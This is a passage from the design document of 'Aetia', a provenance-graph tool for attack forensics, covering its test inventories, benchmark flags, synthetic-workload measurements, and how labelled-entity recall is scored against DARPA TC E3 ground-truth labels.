| every edge carries a list even when it is one, and `source_offset()` is its first element | `every_edge_carries_a_list_of_offsets_even_when_it_is_one`, same file |
| a deduplicated graph keeps its adjacency through a reopen, outgoing and incoming both in timestamp order | `a_deduplicated_graph_keeps_its_adjacency_through_a_reopen`, same file |
| the collapse with `--limit` still records the limit, and answers as a plain build of the same prefix | `dedupe_with_a_limit_records_the_limit_and_answers_like_a_plain_prefix`, `dedupe_equivalence.rs` |
| a short `EdgeOffset` array is rejected on open | `a_deduplicated_snapshot_with_a_short_offset_array_is_rejected`, `snapshot_roundtrip.rs` |
| an interior rotted `EdgeOffsetStart` entry does not panic: once the starts are out of order every edge's `source_offsets()` is an empty list, including an edge whose own bounds are intact, rather than a panic or an offset the writer never stored, and `verify_all` reports the section as corrupt | `bit_rot_inside_the_edge_offset_start_body_does_not_panic_a_query`, same file |
| a deduplicated snapshot records that it was deduplicated, across a reopen — and a plain one records that it was not | `a_deduplicated_build_travels_inside_the_snapshot` and `a_plain_build_travels_as_not_deduplicated`, same file |
| `size_of::<ReportBlock>()` has not moved without the format version moving with it: the expected size is looked up by the current `FORMAT_VERSION`, so a version with no row, or a size that differs from its row, fails | `the_report_block_size_is_pinned_to_the_format_version`, `crates/aetia-graph/src/snapshot/format.rs` |
| a deduplicating build's summary carries the `EDGES DEDUPLICATED` line, and a plain build's does not | `the_summary_says_when_edges_were_deduplicated_and_only_then`, `crates/aetia-cli/tests/build.rs` |
| a wrong `FORMAT_VERSION` is a hard error | `a_wrong_format_version_is_a_hard_error`, `snapshot_roundtrip.rs` |

And the default itself, with the flags and the benchmark's deliberate
divergence from it:

| Claim | Where |
|---|---|
| a `build` with no flag collapses, says so in its summary, and records it in the snapshot | `a_build_with_no_flag_deduplicates_and_says_so`, `crates/aetia-cli/tests/build.rs` |
| `--no-dedupe` keeps every edge, claims no collapse, and records that it did not collapse | `no_dedupe_keeps_every_edge_and_records_that_it_did_not_collapse`, same file |
| `--dedupe` alone still parses and still collapses, so an existing command line keeps working | `the_legacy_dedupe_flag_still_parses_and_still_collapses`, same file |
| `--dedupe` with `--no-dedupe` is a usage error — exit 1, a message naming the conflict, and no snapshot written — rather than a silent precedence rule | `asking_for_both_dedupe_and_no_dedupe_is_a_usage_error`, same file |
| the benchmark's ingest loop still agrees with the pre-collapse build on counts, the whole `IngestReport` and per-section bytes | `the_bench_loop_and_build_agree_on_the_graph_and_the_report`, `crates/aetia-cli/tests/bench_parity.rs` |
| the **default** build differs from that loop only by the collapse: same nodes, fewer edges (5,049 → 4,520 at seed 99), the same sorted multiset of every source offset, and an `IngestReport` identical in every field once `deduped` is normalised — compared as a whole struct, not a list of fields | `the_default_build_differs_from_the_bench_loop_only_by_the_collapse`, same file |
| the results document states the configuration it measured | `the_document_names_the_configuration_it_measured`, the test module of `crates/aetia-bench/src/results.rs`; and `bench_all_writes_a_two_tier_results_document`, `crates/aetia-cli/tests/bench_cmd.rs`, which asserts it against the document the binary really wrote |
| the bench loop and `build` agree across **several** inputs, each manifest row carrying its own name and its own record count | `the_bench_loop_and_build_agree_across_several_inputs`, `crates/aetia-cli/tests/bench_parity.rs`; two traces of different sizes, so a wrong name cannot pass as an equal one |
| a `--input` run names the inputs it read, carries no `scale` or `seed` at all, stays pre-collapse and keeps the gated tier float-free | `a_file_workload_names_the_inputs_it_read_and_no_scale`, `crates/aetia-cli/tests/bench_cmd.rs` |
| `--target` yields one `why` case per selector, named after it, and none of the generated case names | `a_file_workload_measures_one_query_per_named_target`, same file |
| `all` with no `--target` measures no query rather than reporting zeros, and a target matching nothing is an error | `a_file_workload_with_no_target_measures_no_query_rather_than_zero` and `a_target_that_matches_nothing_is_an_error_not_an_empty_case_set`, same file |
| `--baseline` with `--input`, and `--target` without it, are refused at parse time | `bench_refuses_a_baseline_against_a_real_input` and `bench_refuses_a_target_without_a_real_input`, `crates/aetia-cli/tests/binary.rs` — the only file that runs the real executable, because these rules live in clap and the library tests call `run_bench` directly |

**There is deliberately no test that a format 4 snapshot is refused, and adding
one would add nothing.** The check in `snapshot/read.rs` is a single `!=` on a
`u32` against `FORMAT_VERSION`, so "older" and "newer" are not two directions
through the code — they are the same branch, and the test above already takes
it. This is recorded so the absence reads as a decision rather than an
oversight.

The `ReportBlock` size row is the only one that guards a *process* rather than a behaviour.
`ReportBlock` is `#[repr(C)]` and `Pod`, and the derive rejects internal
padding, so an accidental hole cannot appear; what nothing enforced until that
test was that **appending** a field moves the block's serialized size, which
moves `section_bytes.60`, which invalidates the benchmark baseline (§9). That
had already happened here once: format 3 took the block from 272 to 280 bytes
and the branch merged with the baseline still saying 272, repaired by a chore
commit afterwards rather than alongside. `fmt`, `clippy` and the two test runs
cannot see a stale baseline; only the baseline comparison can, and that is the
one check a local run most easily skips. The test puts the failure in the crate
that owns the invariant, where the message can say what to do about it.

### Evaluation (`aetia-eval`)

The evaluation harness (§9) is covered at fixture scale, without the E3
snapshot, across three unit modules and one integration file. It is inventoried
here for the same reason the deduplication table is: this work's own design
document was folded into this one and deleted, so this table is the only place
in the repository that says what is tested and where.

| Claim | Where |
|---|---|
| both committed label files load under the current schema | `the_committed_fixture_label_file_loads` and `the_committed_cadets_label_file_loads`, `crates/aetia-eval/src/labels.rs` |
| every way a label file can fail to mean one thing is refused **by name**: no scenarios, no anchor, no entities in any covered scenario, a selector repeated in one scenario, a selector both present and absent, a selector both with a host and without one, an unknown field, an unknown `outcome` (including the superseded `created` and `attempted`), `coverage` or anchor kind, and a missing, superseded or future `schema_version`; a missing file and malformed JSON each name the path and the defect | the test module of `labels.rs` |
| a coverage declaration carries its evidence or is refused: no note, a whitespace-only note, a note beside no declaration, and a file declaring **every** scenario uncovered are each refused by name, and a covered scenario with no entities is refused however many an uncovered one carries | `a_coverage_declaration_with_no_note_is_refused_by_scenario_name`, `a_coverage_note_of_only_whitespace_is_no_note_at_all`, `a_coverage_note_without_a_declaration_is_refused_by_scenario_name`, `a_file_that_declares_every_scenario_uncovered_is_refused` and `a_covered_scenario_with_no_entities_is_refused_however_many_an_uncovered_one_carries`, same file |
| no load error message carries a lost line continuation, over all twelve `LoadError` variants, and the match that enumerates them has no wildcard, so a new variant cannot quietly escape the check | `no_load_error_message_carries_a_lost_line_continuation`, same file |
| the displayed anchor kind is spelt exactly as its JSON value, so a reader can look an anchor back up | `the_displayed_kind_is_spelt_as_the_json_value`, same file |
| the four-way taxonomy: a found label, a miss, a well-formed selector matching no node, and a malformed one are each counted as themselves and never as another | `recall_counts_present_entities_and_ignores_absent_ones`, `a_present_node_outside_the_closure_is_a_miss`, `a_selector_matching_no_node_is_reported_as_unresolved_not_as_a_miss`, `a_malformed_selector_is_a_label_defect_never_a_miss`, `crates/aetia-eval/src/score.rs` |
| absence is closure-scoped: a selector matching nothing and one whose matches all lie outside the closure are both confirmed absent, while one matching a node inside it is a false presence | `an_absent_entity_that_resolves_but_is_outside_the_closure_is_confirmed_absent` and `an_absent_selector_is_a_false_presence_if_any_matching_node_is_present`, same file |
| an anchor that resolves to nothing, and one that cannot be read, are errors carrying the selector rather than a zero score | `an_unresolvable_anchor_is_an_error_not_a_zero_score` and `an_unreadable_anchor_is_an_error_carrying_the_selector_error`, same file |
| a coverage declaration is an assertion the scorer checks, not an exemption: anchors matching nothing confirm it, **any** one resolving anchor contradicts it and names itself, a selector the resolver cannot read is still an anchor failure, and an uncovered scenario's entities reach no aggregate field | `a_declared_uncovered_scenario_whose_anchors_match_nothing_is_scored_by_nothing`, `a_declared_uncovered_scenario_whose_anchor_resolves_contradicts_its_declaration`, `a_declared_uncovered_scenario_with_a_broken_anchor_selector_still_fails_its_anchor`, `one_resolving_anchor_of_two_contradicts_the_declaration` and `entities_in_an_uncovered_scenario_contribute_to_no_aggregate_field`, same file |
| a label that names a host is met on that host alone, the name compared ignoring ASCII case, and a host the snapshot lacks leaves the scenario unscored whichever label names it | `an_anchor_on_a_host_starts_from_that_host_alone`, `a_label_on_a_host_is_met_by_that_host_alone` and `a_host_the_snapshot_lacks_leaves_the_scenario_unscored`, same file |
| a Windows path is found in any case, on every host that has it, by a query and by a label alike, and no other path is; two labels for one in two cases are refused | `a_windows_path_is_found_in_any_case_and_no_other_is` in `aetia-cli/tests/selectors.rs`, `a_windows_path_twice_is_refused_whatever_its_case` in `aetia-eval/src/labels.rs` |
| all four anchor kinds over a graph built to distinguish the two observation times, and a `descendants` anchor reaching a sibling `why` cannot | `every_anchor_kind_uses_the_observation_time_of_its_own_direction` and `a_descendants_anchor_reaches_a_sibling_that_why_cannot`, same file |
| `addr:` resolution: with and without a port, malformed rather than unmatched, the address map built once for a run that needs it and never for one that does not | `addr_without_a_port_matches_a_node_by_local_and_by_remote_address`, `addr_with_a_port_does_not_match_the_same_ip_at_another_port`, `a_malformed_addr_selector_is_malformed_not_unmatched`, `the_address_map_is_built_once_for_a_run_with_several_addr_selectors` and `a_run_with_no_addr_selector_never_scans_for_addresses`, same file |
| the document carries no float, no "precision" outside the methodology block, and neither spelling of the forbidden caption; `methodology` is pinned to exactly three keys; identical inputs serialize identically; an unevaluated scenario contributes nothing to the aggregate and carries no count fields | the test module of `crates/aetia-eval/src/report.rs` |
| the scenario denominator cannot shrink: evaluated + anchor-failed + not-covered + coverage-contradicted equals the file's own scenario count, over a set holding one of each | `every_scenario_in_the_file_is_in_exactly_one_of_the_four_states`, same file |
| the fingerprint is FNV-1a as documented — the published vectors, and a chunked read equal to a whole one | `fnv1a64_matches_the_published_test_vectors` and `a_chunked_read_gives_the_same_fingerprint_as_a_whole_read`, same file |
| the exit contract end to end: 0 for a success, for a well-formed selector matching no node and for a coverage declaration the dataset bore out, 1 for a missing label file, a failed anchor, a contradicted declaration, a malformed selector and an evaluated scenario with no resolved `present` label — with no figure printed where nothing was measured | `crates/aetia-cli/tests/eval.rs` |
| a run that measured 1 scenario of 4 because three declared themselves uncovered exits **0** and still prints the full scenario total, the three ids, and "this run is not a result"; the uncovered scenario's own block carries no figure; and the document tags both coverage statuses with no counts beside them | `a_run_whose_only_unscored_scenarios_are_declared_uncovered_exits_zero`, `a_run_that_measured_one_scenario_of_four_still_says_it_is_not_a_result`, `an_uncovered_scenario_states_its_declaration_and_shows_no_figure`, `a_contradicted_coverage_declaration_fails_the_run_and_names_the_resolving_anchor` and `the_document_tags_both_coverage_statuses_and_gives_neither_any_counts`, same file |
| `--format json` and `--out` are the same document, the anchor's kind appears in both the text output and the document, and so does the host of an anchor or a label | `the_json_format_and_the_out_file_are_the_same_document`, `the_anchor_line_and_the_document_both_name_the_kind` and `a_host_is_named_beside_each_anchor_and_label`, same file |

The integration file builds its label sets **in test** rather than committing a
second file under `eval/`: a near-duplicate of the fixture file there would sit
beside real ground truth and could be mistaken for it. The committed
`eval/fixture-wget-drop.json` is used for the success path, the absence path and
the two anchor-rewriting tests; every failure mode comes from a label set built
in the test that needs it.

### Layers

1. **Unit tests** per crate.
2. **Golden CLI tests** — byte-exact JSON comparison, enabled by keeping
   timings on stderr.
3. **Property tests** (`proptest`) over generated event streams:
   - building twice from identical bytes yields an identical snapshot hash;
   - snapshot roundtrip is indistinguishable through the public `Graph` API;
   - every edge in any result exists in the graph with matching `src` / `dst`;
   - along every root-to-target path in a `why` result, timestamps are
     non-decreasing toward the target;
   - `n ∈ ancestors(m)` if and only if `m ∈ descendants(n)` under mirrored time
     bounds.
4. **Damaged-input tests** (`crates/aetia-cli/tests/damaged_input.rs`) run the
   built executable over logs and snapshots damaged at random, in files, on
   stdin and in a log that changes while it is followed. A run must end in time,
   by exiting with a documented code and without a panic, must say why when it
   fails, and must leave either no snapshot or one that passes its checksums. The
   damage comes from fixed numbers, so a case is the same one every time, but for
   the timing of a followed log. CI runs
   it on Linux with every other test; the job `damaged-input`, started by hand,
   runs far more cases under a 4 GiB limit.

## 9. Benchmark and Evaluation Harness (`aetia-bench`, `aetia-eval`)

```
aetia bench <build|all> --out results.json
                                     [--scale N] [--seed N] [--iterations N] [--quick]
                                     [--input <path>...] [--target <selector>...]
```

**`--input` measures telemetry already on disk instead of a generated trace**,
several files read as one logical trace exactly as `aetia build` reads them,
because a real dataset arrives that way: E3 CADETS ships as three Avro files of
one topic. It exists because the generated workload has been **measured** not
to resemble a real trace (B.8: median degree 1 against 24), so a figure from it
is a regression yardstick and never a prediction. `--scale` and `--seed` do not
apply to it and are absent from the document rather than left at zero.

**`--target` names a query case by selector, repeatable, and only with
`--input`.** A generated trace reports its own targets — the generator owns the
timeline, so it hands back five structurally chosen entities — which is why its
case set is fixed and `--target` against it is refused at parse time. A real
trace has no such reported structure, so the caller chooses, and each target
becomes one `why` case named after its selector. The selectors are resolved by
the CLI's own grammar (§7) and handed to the benchmark already resolved:
`aetia-bench` has no business owning a user-facing grammar, and could not reach
it anyway. `all` with no target measures **no** query rather than reporting
zeros, because an absent measurement is not a measurement of zero. A selector
matching nothing is an error, as everywhere else.

**`--baseline` with `--input` is refused at parse time.** A real trace's node
counts and degree percentiles are a different population from the generated
workload's, so comparing them against the committed baseline would fail for a
reason that is not a regression — and CI cannot hold a 3.17 GB trace to bless
one from. This is the rule two paragraphs down about a baseline belonging to
the command that blessed it, applied across workloads instead of across modes.

**A real-input run is still a pre-collapse run.** The bench loop drives its own
`GraphBuilder` and never calls `dedupe_edges`, for the four reasons below, and
`--input` changes nothing about that. So a real-trace figure from it is **not
what a default `aetia build` of the same trace costs**; `config.deduped` says
so per run, and [the real-dataset run](e3-run.md) carries the default path's
figure beside it, measured separately.

There is no config file. An earlier draft specified `--config bench.toml`,
which is not implementable: the workspace has no TOML parser and adding one
breaks the no-new-dependency rule. The configuration is three integers, so it
is three flags. `--quick` sets a small scale and iteration count in one word
and is what CI runs.

`ingest` and `query` are not values of the positional. Building the graph is
the ingest, and its phases are already rows in `stage_us`; the query benchmark
cannot run without a graph. Those two words would each have named one existing
mode. `build` measures ingest and graph statistics; `all` adds the query
benchmark, which at large scale is the slow part and can be skipped.

### Measurement paths

**Everything here measures the pre-collapse path, and that is not the product's
default path.** `aetia-bench` drives its own `GraphBuilder`
(`crates/aetia-bench/src/ingest.rs`) rather than going through `build()`, so it
inherits no CLI default, and it never calls `dedupe_edges`. `aetia build`
collapses duplicate edges unless told otherwise (§5, §7). These figures are
therefore **not a measure of default runtime performance**, and must not be
quoted as one: since the default changed, the two are different workloads over
the same input. The results document says so per run — `config.deduped`, below —
so a reader of `bench/results.json` never has to infer which it was.

**The divergence is a decision, not an oversight**, and it is recorded here with
its reasons so a later reader does not "fix" it:

- It is the stricter measurement. Every edge goes through the CSR, so
  construction cost is measured on the full edge set rather than a reduced one.
- It is the stable yardstick for raw edge volume, which is the quantity §5's
  baseline argument is about.
- Following the default would buy no better regression signal and would cost a
  re-bless.
- **It would measure a differently *shaped* graph, not merely a smaller one.**
  This is the strongest of the four and it was measured rather than argued: with
  the bench loop temporarily made to collapse, the quick workload's edge count
  fell from 5,049 to 4,533 — about 10% — and the gate failed on
  `degree_p50` 24 against 21 and `degree_p99` 468 against 455. Collapsing
  duplicate edges changes the degree distribution, so a benchmark that followed
  the default would be gating a different distribution against percentiles
  blessed from this one. The experiment was reverted; nothing in
  `aetia-bench/src/ingest.rs` was committed.

`bench_parity` pins both configurations rather than only the one the benchmark
uses, because a test that stays green while the behaviour it guards has moved is
a failure mode this project has already paid for once: it asserts the
pre-collapse parity, and separately that the default build differs from the
bench loop *only* by the collapse (§8).

**Ingestion and construction** — events per second, MB/s, wall time per stage
(`open_and_index`, `decode_and_push`, `freeze`, `serialize`; parse is not separately
measurable because the adapter decodes lazily inside the push loop), peak RSS via a thin platform shim
(`GetProcessMemoryInfo` on Windows, `/proc/self/status` on Linux).

**Graph statistics** — counts per node and edge kind, degree distribution
percentiles, duplicate-edge ratio, and snapshot size **per section**, so
storage cost is attributed rather than estimated.

**Query** — a fixed query set over N iterations: p50/p95/p99 latency, plus
the three deterministic counters `QueryStats` reports — `frontier_pops`
(expansions performed, the work metric), `edges_examined`, and
`nodes_in_result` (the size of the answer). All three are deterministic and
gated; latency is machine-dependent and is reported only. An earlier draft of
this section said "nodes-visited", which maps to neither field: under a depth
budget a time-respecting traversal expands a node once per level it appears
at, so expansions and answer size are different numbers. See "Frontier order"
in §6 for the two orders and which claims are scoped to which.

**Evaluation** — not measured here at all. It is `aetia-eval`'s, it takes
supplied inputs rather than a generated workload, and it has its own document;
the subsections below it describe it.

### Workload

Benchmarks run on a seeded synthetic CDM trace from `aetia-fixtures`:
`synthetic_trace(dir, scale, seed)`. `scale` is the event count, and entity
counts derive from it at fixed ratios — one process per hundred events, one
file per twenty — so the graph's shape is constant as scale grows and figures
at different scales stay comparable. Entity selection is power-law skewed,
because real telemetry is heavy-tailed; the skew is asserted as a property of
the generated trace rather than assumed.

**The workload now has locality, and its parameters are chosen, not measured
from real telemetry.** Each process has a skewed activity window and a skewed
file working set. A child's window opens inside its parent's and the `Spawn`
edge carries the child's start, so ancestry is time-respecting by construction;
an event takes its timestamp from inside its process's window, so timestamps
are no longer monotonic in record order (the CSR sorts adjacency by timestamp,
and no deterministic metric depends on emission order). Event uuids are
therefore a plain counter, since timestamps are no longer unique. Working sets
are drawn from a *neighbourhood* of the file range, not from the whole of it:
each process gets a home offset and picks from a window of `W = 16` files, with
the skew applied inside the neighbourhood so each one has its own small hub.
`W` is an absolute constant rather than a fraction of the file count, so the
local structure stays fixed while the graph grows. `P·W/F` is 3.2, but that
counts processes whose neighbourhood *covers* a file, not processes that
*touch* it, and it overcounts: working-set sizes are skewed and deduped, the
pick inside a neighbourhood is skewed again, and only about 61% of declared
files are touched at all. Measured distinct process-to-file pairs per touched
file are 1.80 at 2,000 events, 1.78 at 5,000, 1.58 at 20,000 and 1.58 at
100,000: about half of 3.2, and drifting 12% across scale rather than
constant. The first attempt drew working sets
from the whole range with the global skew and was measured to fail: closure
fraction 86.6% at scale 5,000 and 90.3% at 50,000, rising with scale, because
the low-index files landed in nearly every working set and one shared hub
reconnected everything. Small sets drawn globally are sampling, not locality.
Degree skew alone was never the fix: skew shapes the marginal degree
distribution, while closure size is governed by *correlation* — who touches
whom, and when.

**The property is about system size, not trace length.** As the system grows,
a typical closure covers a smaller fraction of it. Measured as the median
closure fraction over about twelve sampled File nodes (every
`(files / 12)`-th in id order), `why` from each, between 2,000 and 20,000
events, at three seeds:

| seed | median fraction at 2k | at 20k | ratio | median closure at 20k |
|---|---|---|---|---|
| 5 | 0.3295 | 0.1738 | 0.527 | 146 |
| 7 | 0.6374 | 0.1779 | 0.279 | 145 |
| 42 | 0.3659 | 0.0857 | 0.234 | 70 |

The fall comes from the entity population growing with scale (one file per
twenty events), not from locality bounding closures as a trace lengthens. With
the file count held constant, the fraction rises, to 0.9465. The statistic is
the median because a single node is not usable: the busiest file's ratio
ranged from 0.059 to 8.940 across ten seeds, and rose ninefold at seed 5. Six
sampled nodes were still unstable (seed 7's small-scale median reached
0.7033); twelve settle. No rate is claimed. The fall is sub-linear in any case,
and real provenance closures are expected to fall faster. The test also floors
the large median closure at 40 nodes, so a collapse of connectivity cannot
register as improved locality (at seed 7, scales 10,000 and 100,000, the
closure once collapsed to 32 of 4,031 nodes and every ratio check still
passed).

**Stated limitation: with the entity population held constant, a longer trace
still saturates (0.9465).** That is the honest boundary of what the locality
work achieved, and what a future generator plan would attack.

At `--quick` (scale 5,000, seed 42, 200 nodes) `nodes_in_result` is 82 (41.0%)
for `why_busiest_file`, 83 (41.5%) for `why_median_touched_file`, 60 (30.0%) for
`why_deepest_tail`, 140 (70.0%) for `impact_mid_depth_process`, and 8 (4.0%) for
`why_busiest_file_at_mid`. **The time bound, not the choice of target, is what
produces a realistic closure:** every unbounded `why` still reaches 30-42% of
the graph and `impact` reaches 70%, while the bounded case reaches 4%. The query
set also now contains `why_busiest_file_budgeted`, so the truncated-frontier
path (`max_nodes` of 8, `truncation_reason == MaxNodes`) is exercised; its 8
nodes is its cap, not an independent measurement. The set also holds
`why_busiest_file_depth_capped`, which sets a non-binding `max_depth` of
1,000,000 so the level-synchronous frontier runs under a cap that cannot bind;
it returns 82 nodes (41.0%), the same as the uncapped `why_busiest_file`, which
gates that the depth path returns the same answer. `mid_time`, the midpoint of
the generated timeline, is reported by the generator as part of
`SyntheticTargets` rather than inferred by the benchmark.

There is no typical case to claim. `why_median_touched_file` is selected as the
median of touched files by touch count and is a second, structurally different
target, but touch count does not predict closure size: 83 nodes against the
hub's 82 at `--quick`, and 142 against 38 at 8,000 events. `busiest_file` is
therefore not a worst case and the median-touched file is not a typical one, and
no ordering between them may be asserted.

Roughly one record in fifty is unmappable, interleaved so severance lands
mid-trace. Most name a process and file that mapped edges also name, so drops
attribute to real nodes; a few name an entity nothing else references, which
exercises `unattributable_drops`. Queries then legitimately report `complete:
false` with a non-empty `severed_at`. At `--quick` this changes the baseline
from zero to `events_unsupported` 100, `unattributable_drops` 110 and
`severed_nodes` 67 (40 inbound, 27 outbound), so drop accounting and severance
are measured rather than idle. The baseline also moved from 300 nodes to 200
(files 250 to 150, processes unchanged at 50) with edges unchanged at 5,049;
`duplicate_edge_ratio_millionths` rose from 379,283 to 896,613, because a
process making many events over a few files repeats pairs constantly, as real
telemetry does; and `degree_p50` went from 13 to 24 and `degree_p99` from 260 to
468. Only three of sixteen edge kinds and two of seven node kinds occur.

**What is still unproven.** The neighbourhood width, the working-set sizes and
the window lengths were picked and then measured; none is derived from real
telemetry. Asserting that a closure fraction falls is not asserting that it
falls at the right rate, and a fixed population still saturates. These figures
await the DARPA TC E3 run (§10) before they can be called representative, and
no latency figure from this workload should be quoted as describing a
provenance query. `query_nodes_in_result` now has real dynamic range (4% to
70% across the cases) and is a usable gated metric alongside `edges_examined`.

The emitted Avro container is not byte-identical between runs — `apache-avro`
writes a random sync marker — but no metric depends on that. File size is
stable, record order is the order the generator emits, and every deterministic
metric is a function of content and read order.

### Evaluation: two separations, both binding

**Status: shipped, and executed on E3 and on E5.** The E5 run is in `e5-run.md`; what
follows is about E3. `aetia eval`, the label file, the scoring
and the evaluation document all exist, are tested at fixture scale, and have now
been run against the real E3 snapshot; §10 records that run and closes its
fourth checklist item as *executed*.

**The figure it produced covers 1 of 4 scenarios.** §3.1 — the one evaluated of
the four — reported a labelled-entity recall of **7 of 7** over a result of
7,301 nodes, and §3.8, §3.13 and §3.14 reported `NOT EVALUATED` because the
paths they anchor on are absent from the published trace. So a figure may
now be stated — and only ever with its **scenario count and its denominators
beside it**. `7 of 7` on its own reads as a verdict on Aetia's retrieval on E3,
and it is not one: it is 7 of the label file's 36 entities, in 1 of its 4
scenarios. That is the same discipline the denominator already carries, applied
to the scope, and it binds in prose, in tables and in any quotation of the
figure anywhere.

**What those seven labels are matters to reading the figure.** §3.1's entity
list is two `path:` labels — `/tmp/vUgefal` and `/var/log/devc` — and five
`addr:` labels, all seven `present`. So the one figure this dataset yielded is
mostly an address-resolution result, and it exercised **no** `absent` label at
all: the file's single one is §3.8's, in a scenario that was never evaluated.

**That cannot be closed on this dataset, and the reason is a finding rather
than an outstanding task.** It is recorded here because "exercised no `absent`
label" otherwise reads as work someone forgot, and it has now been
re-proposed and withdrawn more than once. Absence is closure-scoped, so there
are two arms to exercise and E3 supplies neither.

The **matched-nothing** arm needs an entity the report names and the trace
lacks. §3.1's only candidate is the netcat address netrecon failed to reach,
and that label was considered and refused during transcription; the reason
is recorded in the note on its successful counterpart,
`addr:61.167.39.128:80`. The report spells the failed address three ways, so
no spelling can be defended as *the* address — and, decisively, a connect
that never completed need leave no `NetFlowObject` at all, so confirming that
endpoint absent asserts nothing. Both spellings were checked against the
snapshot (`fnv1a64:6bf4fd0db95dbba6`) and neither resolves, while all five
addresses §3.1 ties to operations that succeeded do resolve. The absence is
therefore real **and** vacuous, which is the asymmetry §3.8's own note names:
a pass there is not evidence of anything.

The **resolves-but-outside-the-closure** arm needs an entity the report names,
the trace holds, and the scenario's closure excludes. §3.1's closure is the
**union** of its two anchors, `why` and `descendants` on the same payload, and
that union is deliberately broad: every entity the report names for §3.1 falls
inside it, which is why recall is 7 of 7. Two of the five addresses,
`139.123.0.113` and `61.167.39.128`, lie outside the backward half and inside
the forward half — so a check of the backward closure alone suggests a gap that
the scored closure does not have.

The other three scenarios cannot supply a candidate either, because they are
declared outside this dataset's coverage. So closing this needs **different
data**, not another transcription pass: it is gated on a further DARPA TC
dataset, which §11 already lists. No label should be added to
`eval/cadets-e3.json` to close it.

The ground truth is `tc_ground_truth_report_e3_update.pdf`, from the
`ground truth/` folder of the same release. **The release ships no
machine-readable labels at all.** That PDF is a narrative incident report: it
describes the engagement in prose, and the one artifact this project uses as its
worked example, `/tmp/vUgefal`, appears there in a transcript of operator
commands rather than in any entity list. So the labels are **transcribed by a
human reading prose**, and the file records that provenance rather than
pretending to be generated.

**Evaluation is a separate command from benchmarking**, and the deviation from
this section's earlier implication of a `bench eval` subcommand is recorded in
these terms:

> Evaluation is exposed as `aetia eval`, not `aetia bench eval`. Benchmarking
> uses internally generated workloads controlled by `--scale` and `--seed`;
> evaluation operates on externally supplied provenance snapshots and label
> files. The commands therefore represent distinct workflows and produce
> independently versioned result documents.

#### Separation one: retrieval is not causal correctness

The harness measures **retrieval** quality. It does not, and must not be
described as, establishing **causal correctness**. These are kept separate in
every report and every claim.

**(a) Node-set retrieval metrics.** Labelled-entity recall of the node set
returned by a query against a labelled set of attack entities, together with
**result size** — the figure any future reduction technique must beat. These
metrics say how well Aetia retrieves the entities an analyst cares about. They
say nothing about whether the edges connecting those nodes describe genuine
causal relationships: an identical node set can be produced by a graph whose
edges are wrong.

**(b) Causal correctness.** Established by different means entirely — the
model's direction invariants, the fixture suite (particularly
`false-dependency`, which is defined by an edge that must be absent), the
timestamp-monotonicity property test, and the `source_offset` evidence chain
that lets any individual edge be traced to the originating telemetry record.

The two are reported under separate headings, and no summary figure combines
them. Reporting a retrieval figure as evidence of causal correctness would claim
more than the evaluation establishes.

#### Separation two: labelled-entity recall is not attack-reconstruction completeness

From **36 labels** nothing about completeness can be claimed. The figure
establishes *coverage of known labelled entities* and no more: it does not
establish that the attack was reconstructed completely, and unlabelled nodes are
**not negatives**. The closure legitimately holds thousands of benign nodes that
are genuinely causally connected, and the report never set out to label them.

Every figure, heading and sentence therefore names the metric in full —
**"labelled-entity recall"** — and never a bare "recall", and no figure is ever
captioned as attack-reconstruction recall. A test asserts that the serialized
document contains neither that caption nor the word "precision" outside the
methodology block, so the naming is pinned rather than remembered.

**No precision is reported, in any form, under any name**, and the reason
travels with the document rather than living only here:

> No precision is reported: the labels name only the entities the ground truth
> records, so an entity that is returned but not labelled is unlabelled rather
> than wrong, and there is no denominator for false positives.

That sentence is the `methodology.note` field of every evaluation document, and
a test pins it, because it is the only place a reader of the document *alone*
learns why the figure has no counterpart. `methodology` is a fixed shape — one
metric string, `precision_reported: false`, and that note — and a test forbids
the word "precision" anywhere else in the serialized document and pins
`methodology`'s keys to exactly those three, so neither a new field nor a renamed
one can smuggle a figure in. The remaining residual is honest and recorded: the
note is free text, so prose could still carry a number. No type prevents that;
this paragraph and review do.

### `aetia eval`

```
aetia eval --snapshot <path> --labels <path> [--out <path>] [--format text|json]
```

Both inputs are required, with no generated fallback and no default path (§7).

**What is scored.** Per scenario, the union of its anchors' closures is taken,
and each `present` label is sought in that node set. Anchors are unlimited
(`Budgets::unlimited()`): a budgeted anchor would truncate the closure and
depress recall in the one way that looks like a real result. A scenario the
label file declares outside this dataset's coverage is scored by **nothing** —
its anchors are still resolved, because the declaration is an assertion and not
an exemption, but no closure is taken and none of its labels is counted.

**The denominator is `present_resolved`** — `present` labels whose selector
resolved to at least one node — and it is always shown beside the numerator.
Four outcomes that look alike are kept apart, and the taxonomy is the point of
the whole command:

| | meaning | effect | in the document |
|---|---|---|---|
| found | resolved, inside the closure | numerator | `present_found`, an integer per scenario and in the aggregate |
| miss | resolved, outside the closure | a retrieval finding, named in the output | `misses`, a list of labels per scenario |
| present unresolved | **well-formed**, matched no node | a **finding about the trace**, outside the denominator | `present_unresolved_selectors`, a list of labels per scenario; `present_unresolved`, its count, in the aggregate |
| `malformed` | the selector could not be parsed | a **label-file defect**, never blamed on retrieval | `malformed`, a list of labels per scenario and its count in the aggregate |

Each label in these lists is its `selector` and its `host`, `null` where the label file
gives none, because one selector may be labelled on several hosts.

**A list and the count of that list never differ only by word order.** The
per-scenario list carries the `_selectors` suffix and the aggregate's integer
does not, because `unresolved_present` beside `present_unresolved` was two
spellings of one concept holding two different types, and the one place a reader
learns this vocabulary is this table. Every aggregate count that *describes a
list* is folded from that list rather than computed by subtraction, so it cannot
disagree with the list it summarises; the counts that describe no list —
`present_found`, `absent_confirmed`, `result_size_total` — are sums of the
per-scenario integers.

Present unresolved and `malformed` are never merged. Folding a transcription
error into the recall figure would conflate label quality with retrieval
quality, which is the one conflation this evaluation exists to prevent; and a
trace that genuinely lacks an entity the ground truth records is exactly the
coverage gap the evaluation exists to surface, so it is reported rather than
hidden and it is not a defect.

**Nothing measured renders "not measurable", never `0 of 0`.** A fraction whose
denominator is zero claims a measurement that did not happen, wherever it
appears — so an evaluated scenario with no resolved `present` label prints
`not measurable (no present label resolved)`, an aggregate with no evaluated
scenario prints `not measurable (no scenario was evaluated)`, and a scenario
with no `absent` label prints `no absent entities labelled`. A scenario whose
anchor did not resolve, or that names a host the snapshot lacks, prints `NOT EVALUATED` with the error **first** and no
figure at all, contributes nothing to the aggregate, and in the document carries
a `status` tag with no count fields to misread. A scenario declared outside the
dataset's coverage prints `NOT COVERED` with its note, and one whose declaration
an anchor contradicted prints `COVERAGE DECLARATION CONTRADICTED` naming that
anchor; both are shaped the same way, declaration first and no figure at all.

**A scenario scored by nothing is still one of the scenarios.** `scenarios` in
the aggregate is always the count in the file, and its composition line carries
